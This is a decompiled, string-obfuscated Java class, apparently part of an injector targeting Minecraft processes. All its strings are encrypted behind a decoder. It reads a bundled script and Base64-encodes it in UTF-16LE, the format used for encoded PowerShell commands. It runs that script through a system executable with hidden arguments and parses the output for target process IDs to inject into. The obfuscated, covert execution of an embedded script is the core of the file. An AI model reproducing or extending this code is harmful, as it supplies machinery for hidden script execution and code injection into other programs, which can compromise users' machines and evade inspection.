package com.snowy.inject;

import com.snowy.auth.S;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;

final class MinecraftFinder {
   private MinecraftFinder() {
   }

   static List<String> find(Consumer<String> var0) throws Exception {
      if (!System.getProperty(S.d("5lyoFumCMxgUCwlF+kI=", -1137993164), "").startsWith(S.d("BtUShopn+lVsPtkZd3k=", -1652111799))) {
         throw new IllegalStateException(
            S.d(
               "wzbM06A4AEuHpeNNoId8W96UM35NnssaonLxYZnLGF9kv+TPeiDDXEqA4O3KfE2KsRL18TqnNaTlt/rsYmiGICmYnUrzyd3XIjGDiC8SVOvIdndEwZ9YtmT7/uYFiyFafg13BIbOXVck5TizmjHa5397cQSei7VdIKLL4zuz",
               80966062
            )
         );
      }

      InputStream var2 = MinecraftFinder.class.getResourceAsStream(S.d("NdqYvxzAlUy5aEfD9jWUmNCl3V0hKP79JFRC7A7VKTY4i/tNHDU=", -85072872));
      if (var2 == null) {
         throw new IOException(
            S.d("FvgiXDlFQBsNKOGU7IOYgpfrx4TecCLu9yCZZ9nb1KDk56FSlfawBhPP2kWFQ032GbnAcmuVIeYksPstOm99uHd7Tv/k6E23HgMCML2wLyG8p7XtN1BATlzBoIjTMQ==", -1681167722)
         );
      }

      String var1;
      try {
         var1 = readAll(var2);
      } finally {
         var2.close();
      }

      String var3 = Base64.getEncoder().encodeToString(var1.getBytes(StandardCharsets.UTF_16LE));
      String var4 = System.getenv(S.d("xM7flyhI1sQcvEx6vevToEz0AHU=", -180352921))
         + S.d("bGXmwWQ3+H1ut4jBH6nk06JGS1rgadM5BuBAGD8YMpGMdB1vUI5xctT7O7eyXuJ+naPiJYTb12GDRh7LiDCkW+BuAfH7lkrGxKZBd2Imw2K75sisCKepJvYxiPwI5w==", 1996365186);
      Process var5 = new ProcessBuilder(
            var4,
            S.d("TaWK6THHShiSXHPblj8kqIZR6RI=", 872434915),
            S.d("MID5jA+pD86kTu2/CsEbwthrA3Swrs8+FHwG2mq/", 380624069),
            S.d("DZFBOboPnycnvlKxA2qVM7wZPtuqXRFU", 250361244),
            S.d("ElFrZHpgeH8JrG+w", 1199388580),
            S.d("plscG+zroI2b5/6ldtw77FFA5vys1BvHkm+v+bbn", -1305854889),
            var3
         )
         .redirectErrorStream(true)
         .start();
      final ByteArrayOutputStream var6 = new ByteArrayOutputStream();
      final InputStream var7 = var5.getInputStream();
      Thread var8 = new Thread(new Runnable() {
         @Override
         public void run() {
            try {
               byte[] var1x = new byte[4096];

               int var2x;
               while ((var2x = var7.read(var1x)) != -1) {
                  var6.write(var1x, 0, var2x);
               }
            } catch (IOException var3x) {
            }
         }
      }, S.d("blFz13o1SwXLDQm6dO+35nT70c5AIoW0D54RzmkOFV4Oa+tKy1+vfw==", -2118485134));
      var8.setDaemon(true);
      var8.start();

      try {
         if (!var5.waitFor(20L, TimeUnit.SECONDS)) {
            throw new IOException(
               S.d(
                  "wjnZFxl1HA5+VT7LjsCC96GDvskzmwZa25pF+zsvdIxDFyOAh5JR6JbS5vvEoW/t5yKDqkNGD0O7JmyX6NYth29HeiTf5mDS62m8iKVf6oZdQaRPIEXmKPtSW+aKOqBS5799uu4Yyb7O9gg+U679C+p7TfM9NaAjZ6zzruSH9JtJ9bhG",
                  2021536998
               )
            );
         }

         var8.join(2000L);
         LinkedHashSet var9 = new LinkedHashSet();

         for (String var13 : new String(var6.toByteArray(), StandardCharsets.UTF_8).split(S.d("WTF/CA==", -253290021))) {
            if (var13.matches(S.d("HZTWmy1nzYiVvz6j6XpMog3Uuz0aJMMhHi1BoEG/", -1908545905))) {
               var9.add(var13.substring(4));
            } else if (var13.startsWith(S.d("DEnBhsBA5DESWA==", 1386042288))) {
               var0.accept(var13.substring(5));
            }
         }

         return new ArrayList<>(var9);
      } finally {
         if (var5.isAlive()) {
            var5.destroyForcibly();
         }
      }
   }

   private static String readAll(InputStream var0) throws IOException {
      ByteArrayOutputStream var1 = new ByteArrayOutputStream();
      byte[] var2 = new byte[4096];

      int var3;
      while ((var3 = var0.read(var2)) != -1) {
         var1.write(var2, 0, var3);
      }

      return new String(var1.toByteArray(), StandardCharsets.UTF_8);
   }
}
